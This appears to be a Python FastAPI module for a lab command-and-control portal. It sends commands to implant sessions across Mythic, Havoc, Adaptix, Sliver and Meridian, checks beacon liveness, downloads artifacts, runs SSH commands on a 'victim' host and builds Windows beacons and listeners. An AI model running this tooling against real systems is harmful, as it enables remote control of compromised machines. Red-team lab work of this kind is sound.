    result = ac.agent_command_raw(agent_id, cmdline)
    if not isinstance(result, dict) or result.get("ok") is not True:
        message = result.get("message") if isinstance(result, dict) else None
        raise cb.BackendError(str(message or "adaptix task was not accepted"))
    task_id = str(result.get("task_id") or "")
    if not task_id:
        raise cb.BackendError("adaptix accepted no correlated task ID")
    return {"task_id": task_id, "result": result}


@app.post("/api/ops/task", dependencies=[Depends(verify_operator_auth)])
def ops_task(req: TaskRequest) -> dict[str, Any]:
    """Queue a real command against a live session, on any backend.

    Each framework gets its own calling convention - the caller passes the
    native syntax for that framework:
      mythic    the raw command line; `shell` is an alias so params must be
                the plain string, not JSON
      meridian  the raw command line
      adaptix   an AxScript command (getuid, ls <dir>, ps list,
                shell <cmdline>, powershell <cmdline>)
      havoc     a shell command line; the portal wraps it in the ProcModule
                task the GUI builds
      sliver    a program + arguments line, executed directly with NO shell
                (no `>`, `|`, `&&`). For shell features wrap explicitly, e.g.
                `cmd.exe "/c whoami > C:\\out.txt"`. Sessions only: beacons
                cannot be tasked with --use.
    """
    try:
        if req.backend == "meridian":
            result = cb.meridian_exec(req.session_id, req.command)
            return {"ok": True, "backend": "meridian",
                    "task_id": result.get("queued"), "result": result}
        if req.backend == "mythic":
            if req.callback_id is not None:
                cid = req.callback_id
            else:
                try:
                    cid = int(req.session_id)
                except (TypeError, ValueError) as exc:
                    raise HTTPException(
                        status_code=400,
                        detail=(
                            "invalid mythic callback id; expected numeric "
                            "callback_id or session_id"
                        ),
                    ) from exc
            cmd_name = (req.task_command or "shell").strip() or "shell"
            if req.params is None:
                cmd_params = req.command
            elif isinstance(req.params, str):
                cmd_params = req.params
            else:
                cmd_params = json.dumps(req.params)
            client = cb.MythicClient()
            # `shell` is an ALIAS command: params is the RAW command line, not JSON.
            out = client.post("/api/v1.4/create_task_webhook",
                              {"input": {"command": cmd_name, "params": cmd_params,
                                         "callback_id": cid}})
            task_id = out.get("id")
            # Preserve the accepted task ID in the response. Result polling is
            # a separate operation; a transient output-store error must not
            # turn accepted tasking into a retryable 502.
            return {"ok": True, "backend": "mythic",
                    "task_id": task_id, "result": out}
        if req.backend == "adaptix":
            return {"ok": True, "backend": "adaptix",
                    **_dispatch_adaptix_task(req.session_id, req.command)}
        if req.backend == "havoc":
            import havoc_client as hv
            return {"ok": True, "backend": "havoc",
                    "result": hv._run(hv.HavocClient().run(
                        req.session_id, req.command, wait=float(req.wait),
                        upload_data_b64=req.upload_data_b64))}
        if req.backend == "sliver":
            import sliver_client as sc
            result = sc.task(req.session_id, req.command)
            return {"ok": True, "backend": "sliver",
                    "task_id": result.get("queued"),
                    "async": bool(result.get("async")),
                    "result": result}
        raise HTTPException(status_code=400,
                            detail=f"unsupported backend '{req.backend}'")
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


def _havoc_alive(session: dict) -> bool:
    """Havoc's session list keeps dead demons forever; liveness must be
    derived from the raw LastCallIn stamp (dd-MM-yyyy HH:mm:ss, teamserver
    container time = UTC) instead of being hardcoded."""
    raw = session.get("raw") or {}
    last = raw.get("LastCallIn")
    if not last:
        return True
    try:
        from datetime import datetime
        dt = datetime.strptime(str(last), "%d-%m-%Y %H:%M:%S")
        dt = dt.replace(tzinfo=UTC)
    except ValueError:
        return True
    sleep = float(session.get("sleep") or 5)
    grace = max(90.0, sleep * 8.0 + 30.0)
    return (datetime.now(UTC) - dt).total_seconds() < grace


def _adaptix_alive(agent: dict) -> bool:
    """Adaptix's agent list also retains dead agents; a_last_tick is the
    unix epoch of the last beacon, so liveness is computed, not assumed."""
    tick = agent.get("a_last_tick")
    if not tick:
        return True
    import time as _time
    sleep = float(agent.get("a_sleep") or 30)
    grace = max(150.0, sleep * 8.0 + 60.0)
    return (_time.time() - float(tick)) < grace


def _mythic_sleep_seconds(sleep_info: Any) -> float:
    default = 10.0
    if not sleep_info:
        return default
    try:
        info = json.loads(str(sleep_info))
    except (TypeError, ValueError):
        return default
    if isinstance(info, dict):
        for key in ("interval", "sleep", "callback_interval"):
            try:
                value = float(info.get(key))
            except (TypeError, ValueError):
                continue
            if value > 0:
                return value
    return default


def _mythic_alive(row: dict[str, Any]) -> bool | None:
    """Compute Mythic callback liveness from last_checkin, not just flags.

    Mythic keeps historical callbacks active=`t`, dead=`f` until the same
    fingerprint returns, so an ancient row otherwise looks permanently live.
    Returns None when the check-in stamp is missing/unparseable (UI UNKNOWN).
    """
    if row.get("active") != "t" or row.get("dead") != "f":
        return False
    last = row.get("last_checkin")
    if not last:
        return None
    text = str(last).strip()
    if text.endswith("Z"):
        text = text[:-1] + "+00:00"
    try:
        dt = datetime.fromisoformat(text)
    except ValueError:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=UTC)
    else:
        dt = dt.astimezone(UTC)
    interval = _mythic_sleep_seconds(row.get("sleep_info"))
    grace = max(150.0, interval * 8.0 + 60.0)
    return (datetime.now(UTC) - dt).total_seconds() < grace


SESSION_BACKEND_TIMEOUT = float(
    os.environ.get("OPS_SESSION_BACKEND_TIMEOUT", "12"))
_ARTIFACT_BACKEND_TIMEOUT = float(
    os.environ.get("OPS_ARTIFACT_BACKEND_TIMEOUT", "15"))
_ARTIFACT_BACKEND_ORDER = ("meridian", "havoc", "mythic")
_SESSION_BACKEND_ORDER = ("mythic", "meridian", "havoc", "adaptix", "sliver")


def _probe_mythic_sessions() -> list[dict[str, Any]]:
    rows = cb.mythic_psql(
        "SELECT id, host, user, pid, os, architecture, active, dead, "
        "process_name, description, last_checkin, sleep_info "
        "FROM callback ORDER BY id DESC LIMIT 50;",
        ["id", "host", "user", "pid", "os", "architecture", "active", "dead",
         "process_name", "description", "last_checkin", "sleep_info"])
    sessions = []
    for r in rows:
        sessions.append({
            "id": str(r.get("id")),
            "backend": "mythic",
            "hostname": r.get("host") or "?",
            "username": r.get("user") or "?",
            "os": f"{r.get('os','?')} {r.get('architecture','')}".strip(),
            "pid": r.get("pid"),
            "process": r.get("process_name") or "?",
            "description": r.get("description") or "",
            "is_alive": _mythic_alive(r),
            # Mythic only marks callbacks dead when a new one with the
            # same fingerprint arrives; expose the check-in stamp too.
            "last_checkin": str(r.get("last_checkin") or ""),
        })
    return sessions


def _probe_meridian_sessions() -> list[dict[str, Any]]:
    return cb.meridian_sessions()


def _probe_havoc_sessions() -> list[dict[str, Any]]:
    import havoc_client as hv
    h = hv._run(hv.HavocClient().list_sessions())
    sessions = []
    for s in h:
        sessions.append({
            "id": s["id"], "backend": "havoc",
            "hostname": s.get("computer") or "?",
            "username": s.get("username") or "?",
            "os": " ".join(x for x in (s.get("os"), s.get("os_build")) if x),
            "pid": s.get("pid"), "is_alive": _havoc_alive(s),
            "elevated": s.get("elevated"),
            "process": s.get("process"),
            "listener": s.get("listener"),
            "sleep": s.get("sleep"),
        })
    return sessions


def _probe_adaptix_sessions() -> list[dict[str, Any]]:
    import adaptix_client as ax
    ac = ax.AdaptixClient()
    ac.login()
    agents = ac.list_agents() or []
    if isinstance(agents, dict):
        agents = agents.get("agents") or agents.get("data") or []
    sessions = []
    for a in agents:
        sessions.append({
            "id": str(a.get("a_id")), "backend": "adaptix",
            "hostname": a.get("a_computer") or "?",
            "username": a.get("a_username") or "?",
            "os": a.get("a_os_desc") or "?",
            "pid": a.get("a_pid"), "is_alive": _adaptix_alive(a),
            "elevated": a.get("a_elevated"),
            "process": a.get("a_process"),
            "listener": a.get("a_listener"),
            "domain": a.get("a_domain"),
            "internal_ip": a.get("a_internal_ip"),
        })
    return sessions


def _probe_sliver_sessions() -> list[dict[str, Any]]:
    import sliver_client as sc
    rows = sc.sessions()
    sessions = []
    for s in rows:
        s["backend"] = "sliver"
        sessions.append(s)
    return sessions


@app.get("/api/ops/sessions")
def ops_sessions() -> dict[str, Any]:
    """Live sessions across every framework, queried concurrently.

    Backends are independent: each future has a bounded wait and every failure
    becomes its own ``backends[name]`` error entry rather than dropping or
    stalling the other frameworks.
    """
    sessions: list[dict[str, Any]] = []
    backends: dict[str, Any] = {}
    probes = {
        "mythic": _probe_mythic_sessions,
        "meridian": _probe_meridian_sessions,
        "havoc": _probe_havoc_sessions,
        "adaptix": _probe_adaptix_sessions,
        "sliver": _probe_sliver_sessions,
    }
    executor = ThreadPoolExecutor(max_workers=5, thread_name_prefix="ops-sessions")
    try:
        futures = {
            name: executor.submit(probes[name])
            for name in _SESSION_BACKEND_ORDER
        }
        for name in _SESSION_BACKEND_ORDER:
            try:
                rows = futures[name].result(timeout=SESSION_BACKEND_TIMEOUT)
            except FuturesTimeoutError:
                backends[name] = {
                    "ok": False,
                    "error": f"query timed out after {SESSION_BACKEND_TIMEOUT:g}s",
                }
                continue
            except Exception as exc:  # noqa: BLE001
                backends[name] = {"ok": False, "error": str(exc)[:200]}
                continue
            if not isinstance(rows, list):
                rows = []
            sessions.extend(rows)
            backends[name] = {"ok": True, "count": len(rows)}
    finally:
        executor.shutdown(wait=False, cancel_futures=True)

    return {"count": len(sessions), "sessions": sessions, "backends": backends}


@app.get("/api/ops/artifacts")
def ops_artifacts() -> dict[str, Any]:
    """Unified metadata for downloadable artifacts across Meridian, Havoc, Mythic.

    Queries are bounded and concurrent; a backend failure is reported per
    backend rather than hiding artifacts from the others. Raw bytes are never
    included in this listing - downloads use the authenticated blob endpoint.
    """
    probes = {
        "meridian": cb.meridian_artifacts,
        "havoc": cb.havoc_artifacts,
        "mythic": cb.mythic_artifacts,
    }
    artifacts: list[dict[str, Any]] = []
    backends: dict[str, Any] = {}
    executor = ThreadPoolExecutor(
        max_workers=3, thread_name_prefix="ops-artifacts")
    try:
        futures = {
            name: executor.submit(probes[name])
            for name in _ARTIFACT_BACKEND_ORDER
        }
        for name in _ARTIFACT_BACKEND_ORDER:
            try:
                rows = futures[name].result(timeout=_ARTIFACT_BACKEND_TIMEOUT)
            except FuturesTimeoutError:
                backends[name] = {
                    "ok": False,
                    "error": f"query timed out after {_ARTIFACT_BACKEND_TIMEOUT:g}s",
                }
                continue
            except Exception as exc:  # noqa: BLE001
                backends[name] = {"ok": False, "error": str(exc)[:200]}
                continue
            if not isinstance(rows, list):
                rows = []
            for row in rows:
                if not isinstance(row, dict):
                    continue
                item = dict(row)
                item["download_url"] = (
                    f"/api/ops/artifacts/{name}/{item.get('id')}"
                    if item.get("bytes_available") and item.get("id") else None
                )
                artifacts.append(item)
            backends[name] = {"ok": True, "count": len(rows)}
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    artifacts.sort(
        key=lambda item: (str(item.get("modified") or ""),
                          str(item.get("id") or "")),
        reverse=True,
    )
    return {
        "ok": True,
        "count": len(artifacts),
        "artifacts": artifacts,
        "backends": backends,
    }


def _safe_artifact_filename(name: str) -> str:
    raw = str(name or "").replace("\\", "/").split("/")[-1]
    cleaned = re.sub(r"[^A-Za-z0-9._-]+", "_", raw).strip("._")
    return (cleaned or "artifact.bin")[:120]


@app.get("/api/ops/artifacts/{backend}/{artifact_id}")
def ops_artifact_download(backend: str, artifact_id: str) -> Response:
    """Authenticated read-only blob download from one artifact backend."""
    fetchers = {
        "meridian": cb.meridian_artifact_bytes,
        "havoc": cb.havoc_artifact_bytes,
        "mythic": cb.mythic_artifact_bytes,
    }
    fetch = fetchers.get(str(backend or "").lower())
    if fetch is None:
        raise HTTPException(status_code=404,
                            detail=f"unknown artifact backend '{backend}'")
    try:
        data, filename = fetch(artifact_id)
    except cb.ArtifactNotFound as exc:
        raise HTTPException(status_code=404, detail=str(exc)) from exc
    except cb.ArtifactUnavailable as exc:
        raise HTTPException(status_code=409, detail=str(exc)) from exc
    except cb.ArtifactTooLarge as exc:
        raise HTTPException(status_code=413, detail=str(exc)) from exc
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc
    safe_name = _safe_artifact_filename(filename)
    return Response(
        content=data,
        media_type="application/octet-stream",
        headers={"Content-Disposition": f'attachment; filename="{safe_name}"'},
    )


@app.get("/api/ops/results")
def ops_results(backend: str, session_id: str | None = None) -> dict[str, Any]:
    """Read real task results.

    For mythic, `session_id` is actually a TASK id: output lives in the
    response table per task, not per callback (see matrix §1.3).
    """
    try:
        if backend == "meridian":
            return {"ok": True, "results": cb.meridian_results(session_id)}
        if backend == "mythic":
            try:
                task_id = int(session_id)
            except (TypeError, ValueError) as exc:
                raise HTTPException(
                    status_code=400,
                    detail="invalid mythic task id; expected numeric session_id",
                ) from exc
            return {"ok": True, "results": cb.mythic_task_output(task_id)}
        if backend == "adaptix":
            # command/raw only QUEUES the AxScript command; the
            # completed-task list carries the real output.
            import adaptix_client as ax
            ac = ax.AdaptixClient()
            ac.login()
            return {"ok": True,
                    "results": ac.completed_tasks(session_id, limit=10)}
        raise HTTPException(status_code=400, detail=f"unsupported backend '{backend}'")
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.post("/api/ops/probe", dependencies=[Depends(verify_operator_auth)])
def ops_probe(req: RedirectorTestRequest) -> dict[str, Any]:
    """Actually probe the redirector. Reports the REAL status, byte length and
    whether the decoy was returned."""
    return cb.probe_redirector(req.url_path, req.headers, req.method)


@app.post("/api/ops/victim", dependencies=[Depends(verify_operator_auth)])
def ops_victim(req: VictimCommandRequest) -> dict[str, Any]:
    """Run a command on the victim target over SSH."""
    result = cb.victim_exec(req.command, timeout=req.timeout)
    if not result.get("ok") and result.get("returncode") not in (0, None):
        raise HTTPException(status_code=502, detail=result.get("stderr", "ssh failed"))
    return result


@app.post("/api/ops/adaptix/listener", dependencies=[Depends(verify_operator_auth)])
def ops_adaptix_listener(req: AdaptixListenerRequest) -> dict[str, Any]:
    """Create/ensure the Adaptix HTTP Beacon listener via the REST API."""
    import adaptix_client as ax
    try:
        ac = ax.AdaptixClient()
        ac.login()
        # Unset fields follow the lab settings: a listener created from the UI
        # always matches the redirector route it has to get past.
        cfg = ax.http_listener_config(
            req.callback_address or f"{_victim_ip()}:"
                                    f"{_cfg_int('redirector_http_port', 80)}",
            req.uri or _prefix("adaptix"),
            req.c2_header or _cfg("c2_header_name"),
            req.c2_header_value or _cfg("c2_header_value"),
            req.port or int(os.environ.get("ADAPTIX_BACKEND_PORT", "80")))
        out = ac.create_listener(req.name, cfg)
        return {"ok": True, "listener": req.name, "response": out,
                "listeners": ac.list_listeners()}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.post("/api/ops/adaptix/agent", dependencies=[Depends(verify_operator_auth)])
def ops_adaptix_agent(req: AdaptixAgentRequest) -> dict[str, Any]:
    """Build a Windows beacon server-side and return base64 for download."""
    import adaptix_client as ax
    try:
        ac = ax.AdaptixClient()
        ac.login()
        cfg = ax.beacon_config(req.sleep, req.jitter, req.arch, req.format)
        data = ac.generate_agent(req.agent, req.listener, cfg, timeout=300)
        return {"ok": True, "agent": req.agent, "listener": req.listener,
                "filename": getattr(ac, "last_filename", "agent.bin"),
                "size": len(data),
                "base64": base64.b64encode(data).decode("ascii")}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/adaptix/agents")
def ops_adaptix_agents() -> dict[str, Any]:
    import adaptix_client as ax
    try:
        ac = ax.AdaptixClient()
        ac.login()
        return {"ok": True, "agents": ac.list_agents()}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.post("/api/ops/adaptix/task", dependencies=[Depends(verify_operator_auth)])
def ops_adaptix_task(req: AdaptixTaskRequest) -> dict[str, Any]:
    """Task an Adaptix agent. Runs server-side via the AxScript engine."""
    try:
        return {"ok": True, **_dispatch_adaptix_task(req.agent_id, req.cmdline)}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/ops/adaptix/results")
def ops_adaptix_results(agent_id: str, limit: int = 50,
                        task_id: str | None = None) -> dict[str, Any]:
    """Completed Adaptix tasks WITH output (synchronous, no WebSocket needed).

    When ``task_id`` is supplied, fetch at least 100 tasks internally and
    filter to the exact ``a_task_id`` match.
    """
    import adaptix_client as ax
    try:
        ac = ax.AdaptixClient()
        ac.login()
        fetch_limit = max(limit, 100) if task_id else limit
        tasks = ac.completed_tasks(agent_id, limit=fetch_limit)
        if task_id:
            tasks = [
                t for t in (tasks or [])
                if isinstance(t, dict)
                and str(t.get("a_task_id") or "") == task_id
            ]
        return {"ok": True, "tasks": tasks}
    except cb.BackendError as exc:
        raise HTTPException(status_code=502, detail=str(exc)) from exc


@app.get("/api/sessions")
def get_fleet_sessions() -> dict[str, Any]:
    """Backward-compatible alias of /api/ops/sessions across all 5 backends."""
    data = dict(ops_sessions())
    data["note"] = (
        "Alias of /api/ops/sessions: live sessions across all five frameworks "
        "(Mythic, Meridian, Havoc, Adaptix, Sliver)."
    )
    return data
